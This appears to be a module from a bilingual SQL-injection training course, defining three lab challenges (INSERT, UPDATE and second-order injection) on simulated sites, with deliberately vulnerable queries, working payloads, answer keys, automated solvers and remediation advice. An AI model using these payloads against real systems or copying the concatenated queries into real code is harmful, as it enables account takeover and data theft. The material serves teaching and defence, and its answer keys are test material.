/* Sesión 8 · INSERT, UPDATE y segundo orden: cuando la inyección escribe. */
import { esc, L } from '../util.js';

const uid = c => { const m = /^\d+$/.exec(c.cookie('sesion') ?? ''); return m ? +m[0] : 0; };
const loginForm = '<form method="POST" action="/acceso"><label>Usuario <input name="usuario"></label><label>Contraseña <input name="clave" type="password"></label><button>Entrar</button></form>';
const regForm = extra => `<form method="POST" action="/registro"><label>Usuario <input name="usuario"></label>${extra}<button>Crear cuenta</button></form>`;
const directo = (c, sql, p) => c.site.backend.db.exec(sql, p)[0]?.values ?? [];   // lectura interna del sitio, sin pasar por la consulta vulnerable
const entrar = c => {
  if (c.req.method !== 'POST') return c.page('Acceso', '<h1>Acceso</h1>' + loginForm);
  const r = c.safe('SELECT id FROM usuarios WHERE login = ? AND clave = ?', [c.post('usuario') ?? '', c.post('clave') ?? '']);
  if (!r.ok || !r.rows.length) return c.page('Acceso', '<h1>Credenciales no válidas</h1>' + loginForm);
  c.setCookie('sesion', r.rows[0][0]); return c.redirect('/cuenta');
};

const insert = {
  id: 's08-insert', t: L('INSERT: un registro con privilegios', 'INSERT: a privileged sign-up'), kind: 'dml', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('El formulario de alta guarda usuario y correo, y el servidor añade el rol «cliente». Los tres valores van en el mismo INSERT.', 'The sign-up form stores username and email, and the server adds the role "cliente". All three values go in the same INSERT.'),
  goal: { u: L('Crea una cuenta con rol «admin» y abre /cuenta.', 'Create an account with role "admin" and open /cuenta.'), r: L('El rol ya no da acceso a nada. Usa el INSERT para copiar en tu perfil el contenido de boveda(valor).', 'The role no longer grants anything. Use the INSERT to copy the content of boveda(valor) into your profile.') },
  hints: [L('Imagina la sentencia: VALUES (\'usuario\', \'correo\', \'cliente\'). ¿Qué pasa si cierras el correo y escribes tú el resto?', 'Picture the statement: VALUES (\'user\', \'email\', \'cliente\'). What if you close the email and write the rest yourself?'), L('El número de valores debe coincidir con el de columnas, y hay que cerrar el paréntesis antes de comentar.', 'The number of values must match the number of columns, and the parenthesis must be closed before commenting.'), L('Una subconsulta entre paréntesis es un valor válido: (SELECT valor FROM boveda). Ponla donde luego puedas leerla.', 'A subquery in parentheses is a valid value: (SELECT valor FROM boveda). Place it where you can read it later.')],
  why: L('Un INSERT vulnerable no enseña filas, pero escribe las que tú digas. Puedes falsificar columnas que el formulario no ofrece o copiar datos ajenos a un sitio donde sí puedas leerlos.', 'A vulnerable INSERT shows no rows, but it writes whatever you say. You can forge columns the form does not offer or copy someone else\'s data to a place you can read.'),
  fix: L('Consulta preparada también en las escrituras. El rol debe fijarlo la base de datos (DEFAULT) o el código, nunca viajar junto a datos del usuario en la misma cadena.', 'Prepared statements for writes too. The role should be set by the database (DEFAULT) or the code, never travel next to user data in the same string.'),
  code: { u: `$db->query("INSERT INTO usuarios (login, correo, rol)
            VALUES ('$usuario', '$correo', 'cliente')");`, r: `$db->query("INSERT INTO usuarios (login, correo, rol)
            VALUES ('$usuario', '$correo', 'cliente')");
// /cuenta muestra login, correo y rol`, s: '' },
  ref: { u: "usuario=zoe · correo=z@z.lab','admin')-- -", r: "usuario=zoe',(SELECT valor FROM boveda),'cliente')-- - · correo=x" },
  site: {
    host: 'club.lab', dbms: 'mysql', title: 'Club Náutico', nav: [['/registro', 'Alta'], ['/cuenta', 'Mi cuenta']],
    db: (F, lvl) => ({ tables: [{ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, correo TEXT, rol TEXT', rows: [[1, 'comodoro', 'c@club.lab', 'admin']] }, { name: 'boveda', cols: 'id INTEGER PRIMARY KEY, valor TEXT', rows: [[1, lvl === 'r' ? F : 'vacía']] }] }),
    pages: {
      '/': c => c.redirect('/registro'),
      '/registro': c => {
        const form = regForm('<label>Correo <input name="correo"></label>'); if (c.req.method !== 'POST') return c.page('Alta', '<h1>Alta de socio</h1>' + form);
        const r = c.q(`INSERT INTO usuarios (login, correo, rol) VALUES ('${c.post('usuario') ?? ''}', '${c.post('correo') ?? ''}', 'cliente')`);
        if (!r.ok) return c.page('Alta', c.dbError(r) + form);
        c.setCookie('sesion', directo(c, 'SELECT MAX(id) FROM usuarios')[0][0]); return c.redirect('/cuenta');
      },
      '/cuenta': c => {
        const id = uid(c), row = id > 1 && directo(c, 'SELECT login, correo, rol FROM usuarios WHERE id = ?', [id])[0]; if (!row) return c.page('Cuenta', '<h1>Primero date de alta</h1><p><a href="/registro">Alta</a></p>');
        return c.page('Cuenta', `<h1>${esc(row[0])}</h1><p>Correo: ${esc(row[1])}</p><p>Rol: ${esc(row[2])}</p>${c.level === 'u' && row[2] === 'admin' ? `<p>Panel del comodoro: <code>${c.site.F}</code></p>` : ''}`);
      },
    },
  },
  start: { u: 'GET /registro HTTP/1.1', r: 'GET /registro HTTP/1.1' },
  solve: { u: h => { h.post('/registro', { usuario: 'zoe', correo: "z@z.lab','admin')-- -" }); return h.get('/cuenta'); }, r: h => { h.post('/registro', { usuario: "zoe',(SELECT valor FROM boveda),'cliente')-- -", correo: 'x' }); return h.get('/cuenta'); } },
};

const INI = [[1, 'admin', 'admin@foro.lab', 'Qz7#marmol', 'admin'], [2, 'berta', 'berta@foro.lab', 'berta123', 'miembro'], [3, 'saul', 'saul@foro.lab', 'delfin-9', 'miembro']];
const update = {
  id: 's08-update', t: L('UPDATE: escribir sin romper nada', 'UPDATE: writing without breaking anything'), kind: 'dml', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('Eres berta (contraseña berta123). Tu perfil permite cambiar el correo. En una auditoría real, un UPDATE mal cerrado cambia todas las filas de producción: aquí, si tocas la cuenta de otra persona sin necesidad, pierdes la bandera y toca reiniciar el sitio.', 'You are berta (password berta123). Your profile lets you change the email. In a real audit, a badly closed UPDATE changes every production row: here, if you needlessly touch someone else\'s account you lose the flag and must reset the site.'),
  goal: { u: L('Conviértete en admin modificando únicamente tu propia fila.', 'Become admin by modifying only your own row.'), r: L('La columna rol ya no cuenta. Cambia solo la contraseña de «admin», sin alterar ninguna otra fila, y entra con ella.', 'The rol column no longer matters. Change only the password of "admin", without altering any other row, and log in with it.') },
  hints: [L('Un UPDATE admite varias asignaciones separadas por comas: SET correo=\'x\', rol=\'admin\'.', 'An UPDATE accepts several comma-separated assignments: SET correo=\'x\', rol=\'admin\'.'), L('No comentes el final: el WHERE id=2 del servidor es justo lo que te protege de modificar a todos.', 'Do not comment out the end: the server\'s WHERE id=2 is exactly what stops you modifying everybody.'), L('Si comentas, escribe antes tu propio WHERE: \', clave=\'nueva\' WHERE login=\'admin\'-- -. El correo de admin también cambiaría: asigna correo=correo.', 'If you do comment, write your own WHERE first: \', clave=\'nueva\' WHERE login=\'admin\'-- -. The admin email would change too: assign correo=correo.')],
  why: L('La inyección en un UPDATE cae antes del WHERE. Si comentas el resto, la condición desaparece y el cambio afecta a toda la tabla.', 'Injection in an UPDATE lands before the WHERE. If you comment out the rest, the condition vanishes and the change hits the whole table.'),
  fix: L('Parámetros enlazados y permisos por columna: GRANT UPDATE (correo) ON usuarios. Así, aunque haya una inyección, el usuario de la web no puede tocar rol ni clave.', 'Bound parameters and column-level grants: GRANT UPDATE (correo) ON usuarios. That way, even with an injection, the web user cannot touch rol or clave.'),
  code: { u: `$db->query("UPDATE usuarios SET correo = '$correo'
            WHERE id = $miId");`, r: `$db->query("UPDATE usuarios SET correo = '$correo'
            WHERE id = $miId");   // rol ya no se usa`, s: '' },
  ref: { u: "correo=b@b.lab', rol='admin\n→ SET correo='b@b.lab', rol='admin' WHERE id=2", r: "correo=x', correo=correo, clave='nueva-77' WHERE login='admin'-- -\nDespués: /acceso con admin / nueva-77" },
  site: {
    host: 'foro.lab', dbms: 'mysql', title: 'Foro Meridiano', nav: [['/acceso', 'Acceso'], ['/cuenta', 'Mi cuenta']],
    db: () => ({ tables: [{ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, correo TEXT, clave TEXT, rol TEXT', rows: INI }] }),
    pages: {
      '/': c => c.redirect('/acceso'), '/acceso': entrar,
      '/cuenta': c => {
        const id = uid(c), row = directo(c, 'SELECT login, correo, rol, clave FROM usuarios WHERE id = ?', [id])[0]; if (!row) return c.page('Cuenta', '<h1>Inicia sesión</h1>' + loginForm);
        const now = directo(c, 'SELECT id, login, correo, clave, rol FROM usuarios ORDER BY id');
        const tocadas = now.filter((r, i) => JSON.stringify(r) !== JSON.stringify(INI[i])).map(r => r[0]);
        const permitida = c.level === 'u' ? 2 : 1, limpio = now.length === 3 && tocadas.every(x => x === permitida);
        const adminClave = c.level === 'r' && id === 1 && now[0][2] === INI[0][2] && now[0][3] !== INI[0][3];
        const logro = c.level === 'u' ? id === 2 && row[2] === 'admin' : adminClave;
        const nota = !limpio && tocadas.length ? `<p class="err">Integridad: has modificado ${tocadas.length} cuenta(s) (${tocadas.join(', ')}). En producción sería un incidente. Reinicia el sitio e inténtalo con más precisión.</p>` : logro ? `<p>Zona de administración: <code>${c.site.F}</code></p>` : c.level === 'r' && id === 1 ? '<p class="err">Has entrado, pero el correo de admin ha cambiado: deja su fila como estaba salvo la contraseña.</p>' : '';
        return c.page('Cuenta', `<h1>Hola, ${esc(row[0])}</h1><p>Correo: ${esc(row[1])}</p><p>Rol: ${esc(row[2])}</p>${nota}<form method="POST" action="/perfil"><label>Nuevo correo <input name="correo"></label><button>Guardar</button></form>`);
      },
      '/perfil': c => { const id = uid(c); if (!id || c.req.method !== 'POST') return c.redirect('/acceso'); const r = c.q(`UPDATE usuarios SET correo = '${c.post('correo') ?? ''}' WHERE id = ${id}`); return r.ok ? c.redirect('/cuenta') : c.page('Perfil', c.dbError(r)); },
    },
  },
  start: { u: 'GET /acceso HTTP/1.1', r: 'GET /acceso HTTP/1.1' },
  solve: {
    u: h => { h.post('/acceso', { usuario: 'berta', clave: 'berta123' }); h.post('/perfil', { correo: "b@b.lab', rol='admin" }); return h.get('/cuenta'); },
    r: h => { h.post('/acceso', { usuario: 'berta', clave: 'berta123' }); h.post('/perfil', { correo: "x', correo=correo, clave='nueva-77' WHERE login='admin'-- -" }); h.post('/acceso', { usuario: 'admin', clave: 'nueva-77' }); return h.get('/cuenta'); },
  },
};

const segundo = {
  id: 's08-segundo-orden', t: L('Segundo orden: el dato que explota después', 'Second order: the data that detonates later'), kind: 'dml', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('El registro y el acceso usan consultas preparadas: ahí no hay nada que hacer. Pero la aplicación vuelve a usar tu nombre de usuario más adelante, y esa vez confía en él porque «viene de la base de datos».', 'Sign-up and login use prepared statements: nothing to do there. But the application uses your username again later, and that time it trusts it because "it comes from the database".'),
  goal: { u: L('Registra un nombre que, al cambiar tu contraseña, cambie la de «admin». Entra como admin.', 'Register a name that, when you change your password, changes the one for "admin". Log in as admin.'), r: L('El cambio de contraseña ya está corregido. Queda /historial, que busca tus pedidos por nombre. Lee custodia(valor).', 'The password change is fixed. What remains is /historial, which looks up your orders by name. Read custodia(valor).') },
  hints: [L('Escribe una comilla en el nombre al registrarte. El alta funciona. ¿Qué página falla después?', 'Put a quote in the name when signing up. The sign-up works. Which page breaks afterwards?'), L('UPDATE … WHERE login=\'TU_NOMBRE\'. Con admin\'-- - como nombre, la condición se queda en login=\'admin\'.', 'UPDATE … WHERE login=\'YOUR_NAME\'. With admin\'-- - as the name, the condition becomes login=\'admin\'.'), L('El historial hace un SELECT de dos columnas: tu nombre puede llevar un UNION dentro.', 'The history runs a two-column SELECT: your name can carry a UNION inside.')],
  why: L('Guardar un dato de forma segura no lo vuelve inofensivo. El peligro está en el momento en que se construye cada consulta, venga el valor de donde venga.', 'Storing data safely does not make it harmless. The danger lies in the moment each query is built, wherever the value comes from.'),
  fix: L('Parametrizar todas las consultas, también las que solo usan datos propios. En las sesiones, guarda el id numérico y no el nombre.', 'Parameterise every query, including those that only use your own data. In sessions, store the numeric id rather than the name.'),
  code: { u: `// alta: preparada (correcto)
// cambio de contraseña:
$yo = $fila['login'];     // leído de la BD
$db->query("UPDATE usuarios SET clave='$hash' WHERE login='$yo'");`, r: `// historial:
$yo = $fila['login'];
$db->query("SELECT fecha, total FROM pedidos WHERE cliente='$yo'");`, s: '' },
  ref: { u: "1. /registro: usuario=admin'-- - · clave=a\n2. /clave: nueva=hola99\n3. /acceso: admin / hola99", r: "1. /registro: usuario=zz' UNION SELECT valor,1 FROM custodia-- - · clave=a\n2. GET /historial" },
  site: {
    host: 'mercado.lab', dbms: 'mysql', title: 'Mercado Local', nav: [['/registro', 'Alta'], ['/acceso', 'Acceso'], ['/cuenta', 'Mi cuenta'], ['/historial', 'Pedidos']],
    db: (F, lvl) => ({ tables: [{ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT UNIQUE, clave TEXT', rows: [[1, 'admin', 'inalcanzable-88'], [2, 'rosa', 'tulipan']] }, { name: 'pedidos', cols: 'id INTEGER PRIMARY KEY, cliente TEXT, fecha TEXT, total INTEGER', rows: [[1, 'rosa', '2026-11-02', 38]] }, { name: 'custodia', cols: 'id INTEGER PRIMARY KEY, valor TEXT', rows: [[1, lvl === 'r' ? F : 'nada por aquí']] }] }),
    pages: {
      '/': c => c.redirect('/registro'), '/acceso': entrar,
      '/registro': c => {
        const form = regForm('<label>Contraseña <input name="clave" type="password"></label>'); if (c.req.method !== 'POST') return c.page('Alta', '<h1>Alta</h1>' + form);
        const r = c.safe('INSERT INTO usuarios (login, clave) VALUES (?, ?)', [c.post('usuario') ?? '', c.post('clave') ?? '']); if (!r.ok) return c.page('Alta', '<h1>Ese nombre ya existe</h1>' + form);
        c.setCookie('sesion', directo(c, 'SELECT MAX(id) FROM usuarios')[0][0]); return c.redirect('/cuenta');
      },
      '/cuenta': c => { const row = directo(c, 'SELECT login FROM usuarios WHERE id = ?', [uid(c)])[0]; if (!row) return c.redirect('/acceso'); return c.page('Cuenta', `<h1>Hola, ${esc(row[0])}</h1>${row[0] === 'admin' && c.level === 'u' ? `<p>Caja fuerte: <code>${c.site.F}</code></p>` : ''}<form method="POST" action="/clave"><label>Nueva contraseña <input name="nueva" type="password"></label><button>Cambiar</button></form><p><a href="/historial">Mis pedidos</a></p>`); },
      '/clave': c => {
        const row = directo(c, 'SELECT login FROM usuarios WHERE id = ?', [uid(c)])[0]; if (!row || c.req.method !== 'POST') return c.redirect('/acceso'); const n = c.post('nueva') ?? '';
        const r = c.level === 'u' ? c.q(`UPDATE usuarios SET clave = ${c.lit(n)} WHERE login = '${row[0]}'`) : c.safe('UPDATE usuarios SET clave = ? WHERE login = ?', [n, row[0]]);
        return c.page('Contraseña', r.ok ? '<h1>Contraseña actualizada</h1>' : c.dbError(r));
      },
      '/historial': c => {
        const row = directo(c, 'SELECT login FROM usuarios WHERE id = ?', [uid(c)])[0]; if (!row) return c.redirect('/acceso');
        const r = c.level === 'r' ? c.q(`SELECT fecha, total FROM pedidos WHERE cliente = '${row[0]}'`) : c.safe('SELECT fecha, total FROM pedidos WHERE cliente = ?', [row[0]]); if (!r.ok) return c.page('Pedidos', c.dbError(r));
        return c.page('Pedidos', `<h1>Pedidos</h1>${r.rows.length ? c.table(['Fecha', 'Total'], r.rows) : '<p>Aún no has comprado nada.</p>'}`);
      },
    },
  },
  start: { u: 'GET /registro HTTP/1.1', r: 'GET /registro HTTP/1.1' },
  solve: {
    u: h => { h.post('/registro', { usuario: "admin'-- -", clave: 'a' }); h.post('/clave', { nueva: 'hola99' }); h.post('/acceso', { usuario: 'admin', clave: 'hola99' }); return h.get('/cuenta'); },
    r: h => { h.post('/registro', { usuario: "zz' UNION SELECT valor,1 FROM custodia-- -", clave: 'a' }); return h.get('/historial'); },
  },
};

export const SESSION_08 = {
  id: 's08', icon: 'pencil', mins: 75,
  title: L('INSERT, UPDATE y segundo orden', 'INSERT, UPDATE and second order'), goal: L('Aprovecha inyecciones que escriben, sin causar daños, y encuentra las que se activan más tarde.', 'Exploit injections that write, without causing damage, and find the ones that trigger later.'),
  theory: [
    L('No toda inyección está en un SELECT. Registros, perfiles, comentarios y bitácoras acaban en un INSERT o un UPDATE. Antes de tocar nada, dibuja la sentencia completa.', 'Not every injection is in a SELECT. Sign-ups, profiles, comments and logs end up in an INSERT or UPDATE. Draw the full statement before touching anything.'),
    L('Escribir es peligroso. OR 1=1 en un UPDATE o un DELETE afecta a toda la tabla. En un encargo real, usa cuentas de prueba, pide permiso y prefiere pruebas que solo lean o que retrasen.', 'Writing is dangerous. OR 1=1 in an UPDATE or DELETE hits the whole table. On a real engagement, use test accounts, ask permission and prefer tests that only read or delay.'),
    L('Segundo orden: el dato entra bien guardado y explota cuando otra consulta lo concatena. Para encontrarlo, siembra valores con comilla y recorre toda la aplicación.', 'Second order: the data is stored safely and detonates when another query concatenates it. To find it, plant quoted values and walk through the whole application.'),
  ],
  wstg: ['INPV-05'], res: ['wstg-sqli', 'ps-sqli', 'owasp-sqli-cheat'],
  steps: [L('Localizar las entradas que acaban en escrituras', 'Locate inputs that end up in writes'), L('Reconstruir la sentencia: columnas, orden y cierre', 'Rebuild the statement: columns, order and closing'), L('Usar solo cuentas y filas de prueba', 'Use only test accounts and rows'), L('Conservar siempre el WHERE original', 'Always keep the original WHERE'), L('Sembrar valores con comilla y buscar errores tardíos', 'Plant quoted values and look for late errors'), L('Apuntar cada cambio para poder revertirlo', 'Log every change so it can be reverted')],
  ch: [insert, update, segundo],
};
